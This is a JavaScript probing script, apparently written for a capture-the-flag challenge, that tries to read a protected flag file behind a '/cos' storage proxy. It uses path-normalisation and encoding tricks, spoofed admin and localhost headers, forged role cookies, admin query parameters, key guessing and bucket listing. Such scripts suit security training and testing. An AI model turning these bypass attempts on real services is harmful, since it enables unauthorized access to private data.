import { req, login, me } from './cli.mjs';

const u = await login('u6677', 'Passw0rd!');
const sid = u.sid;
console.log('sid', sid);

async function t(label, path, opts = {}) {
  const r = await req(path, { sid, ...opts });
  const first = r.text.replace(/\s+/g, ' ').slice(0, 220);
  console.log(label.padEnd(46), '|', r.status, '|', first);
}

console.log('\n### no session, and session variants');
await t('no sid', '/cos/blog-assets-1250000000/flag-part2.txt', { sid: undefined });
await t('bogus sid', '/cos/blog-assets-1250000000/flag-part2.txt', { sid: 'f'.repeat(32) });

console.log('\n### path normalization / encoding tricks');
const tricks = [
  '/cos/blog-assets-1250000000/flag-part2.txt',
  '/cos/blog-assets-1250000000//flag-part2.txt',
  '/cos//blog-assets-1250000000/flag-part2.txt',
  '/cos/./blog-assets-1250000000/flag-part2.txt',
  '/cos/x/../blog-assets-1250000000/flag-part2.txt',
  '/cos/blog-assets-1250000000/./flag-part2.txt',
  '/cos/BLOG-ASSETS-1250000000/flag-part2.txt',
  '/cos/blog-assets-1250000000./flag-part2.txt',
  '/cos/%62log-assets-1250000000/flag-part2.txt',
  '/cos/blog-assets-1250000000/%66lag-part2.txt',
  '/cos/blog-assets%2d1250000000/flag-part2.txt',
  '/cos/blog-assets-1250000000/flag-part2.txt/',
  '/cos/blog-assets-1250000000/flag-part2.txt%00',
  '/cos/blog-assets-1250000000/flag-part2.txt?x=1',
  '/cos/blog-assets-1250000000/././flag-part2.txt',
  '/cos/blog-assets-1250000000/../blog-assets-1250000000/flag-part2.txt',
  '/cos/ blog-assets-1250000000/flag-part2.txt',
  '/cos/blog-assets-1250000000\\/flag-part2.txt',
  '/cos/blog-assets-1250000000/flag-part2.txt;a=1',
  '/cos/blog-assets-1250000000/flag-part2%2etxt',
  '/cos/blog-assets-1250000000/flag-part2%2Etxt',
];
for (const p of tricks) await t(p, p);

console.log('\n### headers on /cos');
for (const h of [
  { 'X-Admin': '1' }, { 'X-Role': 'admin' }, { Role: 'admin' },
  { 'X-Forwarded-For': '127.0.0.1' }, { 'X-Real-IP': '127.0.0.1' },
  { Referer: 'http://127.0.0.1/' }, { Origin: 'http://127.0.0.1' },
  { 'X-Cos-Security-Token': 'x' }, { Authorization: 'admin' },
  { 'X-Forwarded-Prefix': '/admin' }, { 'X-Original-URL': '/admin/cos/blog-assets-1250000000/flag-part2.txt' },
]) {
  const r = await req('/cos/blog-assets-1250000000/flag-part2.txt', { sid, headers: h });
  console.log(JSON.stringify(h).padEnd(48), '|', r.status, '|', r.text.replace(/\s+/g, ' ').slice(0, 140));
}

console.log('\n### cookies');
for (const c of [
  'sid=' + sid + '; role=admin', 'sid=' + sid + '; is_admin=1', 'sid=' + sid + '; admin=1',
  'sid=' + sid + '; user=admin', 'role=admin; sid=' + sid, 'sid=' + sid + '; username=admin',
]) {
  const r = await req('/cos/blog-assets-1250000000/flag-part2.txt', { headers: { Cookie: c } });
  console.log(c.replace(sid, 'SID').padEnd(48), '|', r.status, '|', r.text.replace(/\s+/g, ' ').slice(0, 140));
}

console.log('\n### query params');
for (const q of ['?admin=1', '?role=admin', '?as=admin', '?user=admin', '?debug=1', '?page_id=MjAyNg==']) {
  const r = await req('/cos/blog-assets-1250000000/flag-part2.txt' + q, { sid });
  console.log(q.padEnd(20), '|', r.status, '|', r.text.replace(/\s+/g, ' ').slice(0, 140));
}

console.log('\n### other keys in bucket');
for (const k of ['flag-part2.txt', 'flag-part1.txt', 'flag.txt', 'index.html', 'a', 'images/1.png', 'part2.txt', 'flag-part2', 'FLAG-PART2.TXT', '']) {
  const r = await req('/cos/blog-assets-1250000000/' + k, { sid });
  console.log(k.padEnd(20), '|', r.status, '|', r.text.replace(/\s+/g, ' ').slice(0, 140));
}

console.log('\n### list bucket');
for (const p of ['/cos/blog-assets-1250000000/', '/cos/blog-assets-1250000000', '/cos/blog-assets-1250000000?list-type=2', '/cos/blog-assets-1250000000/?prefix=']) {
  const r = await req(p, { sid });
  console.log(p.padEnd(48), '|', r.status, '|', r.text.replace(/\s+/g, ' ').slice(0, 160));
}
